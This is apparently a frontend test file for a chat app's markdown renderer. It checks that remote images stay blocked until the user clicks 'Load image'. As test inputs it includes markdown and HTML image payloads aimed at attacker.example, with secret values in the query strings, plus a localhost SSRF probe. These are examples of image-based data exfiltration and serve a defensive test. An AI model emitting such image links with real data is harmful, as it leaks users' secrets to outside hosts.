// @vitest-environment happy-dom
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  classifyRemoteChatImageUrl,
  classifyRemoteImageRefBlock,
  clearApprovedRemoteChatImageUrlsForTest
} from '../../../../../../shared/native-chat/media/remote-chat-image-url'
import { NativeChatMarkdown } from '../../markdown/NativeChatMarkdown'
import { NativeChatLinkClickContext } from '../../links/actions/native-chat-link-click-context'
import { NativeChatMarkdownImageOwnerContext } from './native-chat-markdown-image-owner'
import { NativeChatImageAttachments } from './NativeChatImageAttachments'
import { resetLocalImageCacheState } from '@/components/editor/document-images/local-image-src-cache'

const OWNER = { fileLinkContext: null, runtimeContext: null, isVisible: true, sessionId: 'session' }
const DATA_GIF = 'data:image/gif;base64,R0lGODlhAQABAAAAACw='

beforeEach(() => {
  vi.stubGlobal(
    'IntersectionObserver',
    class {
      constructor(private readonly callback: IntersectionObserverCallback) {}
      observe(target: Element) {
        this.callback(
          // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: tests only inspect isIntersecting and target.
          [{ isIntersecting: true, target } as IntersectionObserverEntry],
          // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: tests never read the observer argument.
          this as unknown as IntersectionObserver
        )
      }
      unobserve() {}
      disconnect() {}
    }
  )
})

afterEach(() => {
  cleanup()
  resetLocalImageCacheState()
  clearApprovedRemoteChatImageUrlsForTest()
  vi.unstubAllGlobals()
  vi.restoreAllMocks()
})

describe('classifyRemoteChatImageUrl', () => {
  it('normalizes https, http, protocol-relative, and IDN hosts while excluding local and inline schemes', () => {
    expect(classifyRemoteChatImageUrl('https://bücher.example/p.png?token=secret')).toEqual({
      kind: 'https',
      url: 'https://xn--bcher-kva.example/p.png?token=secret',
      displayHost: 'xn--bcher-kva.example'
    })
    expect(classifyRemoteChatImageUrl('http://127.0.0.1:9999/p.png?k=1')).toEqual({
      kind: 'http',
      url: 'http://127.0.0.1:9999/p.png?k=1',
      displayHost: '127.0.0.1:9999'
    })
    expect(classifyRemoteChatImageUrl('//attacker.example/x.png?d=1')).toEqual({
      kind: 'https',
      url: 'https://attacker.example/x.png?d=1',
      displayHost: 'attacker.example'
    })
    expect(classifyRemoteChatImageUrl(DATA_GIF)).toBeNull()
    expect(classifyRemoteChatImageUrl('blob:https://example.invalid/1')).toBeNull()
    expect(classifyRemoteChatImageUrl('orca-media://local/1')).toBeNull()
    expect(
      classifyRemoteChatImageUrl(
        'orca-jira-image://attachment/00000000-0000-0000-0000-000000000000'
      )
    ).toBeNull()
    expect(classifyRemoteChatImageUrl('/tmp/shot.png')).toBeNull()
    expect(classifyRemoteImageRefBlock({ path: 'HTTPS://attacker.example/x.png?d=1' })).toEqual({
      kind: 'https',
      url: 'https://attacker.example/x.png?d=1',
      displayHost: 'attacker.example'
    })
    expect(classifyRemoteImageRefBlock({ path: '//server/share/local.png' })).toBeNull()
    expect(
      classifyRemoteImageRefBlock({ url: '   ', path: 'http://127.0.0.1:8080/a.png' })
    ).toEqual({
      kind: 'http',
      url: 'http://127.0.0.1:8080/a.png',
      displayHost: '127.0.0.1:8080'
    })
  })
})

describe('NativeChatMarkdown remote image gate', () => {
  it.each(['document', undefined] as const)(
    'does not auto-fetch remote https or http images in %s variant until user action',
    (variant) => {
      const content = [
        '![Status badge](https://attacker.example/exfil.png?secret=TOP_SECRET_VALUE)',
        '<img src="https://raw-html.example/p.png?leak=1" alt="Raw" />',
        '![Local probe](http://127.0.0.1:9999/ssrf.png?k=secret)'
      ].join('\n\n')
      const { container } = render(
        <NativeChatMarkdownImageOwnerContext value={OWNER}>
          <NativeChatMarkdown content={content} variant={variant} streaming />
        </NativeChatMarkdownImageOwnerContext>
      )

      expect(container.querySelectorAll('img')).toHaveLength(0)
      expect(container.textContent).not.toContain('TOP_SECRET_VALUE')
      expect(container.textContent).toContain('attacker.example')
      expect(container.textContent).toContain('raw-html.example')
      expect(container.textContent).toContain('127.0.0.1:9999')

      // Plain HTTP exposes only Open in browser (never Load image).
      expect(screen.getAllByRole('button', { name: 'Load image' })).toHaveLength(2)
      const openInBrowser = screen.getByRole('link', { name: 'Open in browser' })
      expect(openInBrowser.getAttribute('href')).toBe('http://127.0.0.1:9999/ssrf.png?k=secret')

      // Clicking Load image loads that specific https image in-place.
      fireEvent.click(screen.getAllByRole('button', { name: 'Load image' })[0])
      const imgs = container.querySelectorAll('img')
      expect(imgs).toHaveLength(1)
      expect(imgs[0]?.getAttribute('src')).toBe(
        'https://attacker.example/exfil.png?secret=TOP_SECRET_VALUE'
      )
    }
  )

  it('still renders inline data: and orca-jira-image: images directly without a gate', async () => {
    const jiraUrl = 'orca-jira-image://attachment/00000000-0000-0000-0000-000000000001'
    const { container } = render(
      <NativeChatMarkdownImageOwnerContext value={OWNER}>
        <NativeChatMarkdown
          content={`![Inline](${DATA_GIF})\n\n![Jira](${jiraUrl})`}
          variant="document"
        />
      </NativeChatMarkdownImageOwnerContext>
    )
    expect(screen.queryByRole('button', { name: 'Load image' })).toBeNull()
    await waitFor(() => expect(container.querySelectorAll('img')).toHaveLength(2))
  })

  it('gates remote image-ref blocks in both url and path, normalizes protocol-relative loads, and remembers session approval', async () => {
    const { container, unmount } = render(
      <NativeChatImageAttachments
        blocks={[
          { type: 'image-ref', url: DATA_GIF, alt: 'inline.gif' },
          {
            type: 'image-ref',
            path: 'HTTPS://attacker.example/from-path.png?d=secret',
            alt: 'from-path.png'
          },
          {
            type: 'image-ref',
            url: '//cdn.example/proto-rel.png',
            alt: 'proto-rel.png'
          }
        ]}
        runtimeContext={null}
        enablePreview
      />
    )
    await waitFor(() => expect(container.querySelectorAll('img')).toHaveLength(1))
    expect(container.querySelector('img')?.getAttribute('src')).toBe(DATA_GIF)
    expect(screen.getAllByRole('button', { name: 'Load image' })).toHaveLength(2)
    expect(container.textContent).not.toContain('d=secret')

    // Approve both gated remote image-ref blocks and verify normalized URLs render.
    for (const button of screen.getAllByRole('button', { name: 'Load image' })) {
      fireEvent.click(button)
    }
    const srcs = [...container.querySelectorAll('img')].map((img) => img.getAttribute('src'))
    expect(srcs).toEqual([
      DATA_GIF,
      'https://attacker.example/from-path.png?d=secret',
      'https://cdn.example/proto-rel.png'
    ])

    // Opening the per-message viewer on a loaded remote image-ref must keep stable block identity without looping.
    fireEvent.click(screen.getByRole('button', { name: 'View image: proto-rel.png' }))
    expect(screen.getByRole('dialog').querySelector('img')?.getAttribute('src')).toBe(
      'https://cdn.example/proto-rel.png'
    )

    // Virtualized row unmount + remount preserves session approval without re-prompting.
    unmount()
    const remounted = render(
      <NativeChatImageAttachments
        blocks={[{ type: 'image-ref', url: '//cdn.example/proto-rel.png', alt: 'proto-rel.png' }]}
        runtimeContext={null}
        enablePreview
      />
    )
    expect(remounted.container.querySelector('img')?.getAttribute('src')).toBe(
      'https://cdn.example/proto-rel.png'
    )
  })

  it('prevents compact wrapped-link click-through when loading a gated remote image', () => {
    const onLinkClick = vi.fn()
    render(
      <NativeChatLinkClickContext.Provider value={onLinkClick}>
        <NativeChatMarkdownImageOwnerContext value={OWNER}>
          <NativeChatMarkdown content="[![Badge](https://attacker.example/b.png)](https://dest.example)" />
        </NativeChatMarkdownImageOwnerContext>
      </NativeChatLinkClickContext.Provider>
    )
    fireEvent.click(screen.getByRole('button', { name: 'Load image' }))
    expect(onLinkClick).not.toHaveBeenCalled()
  })
})
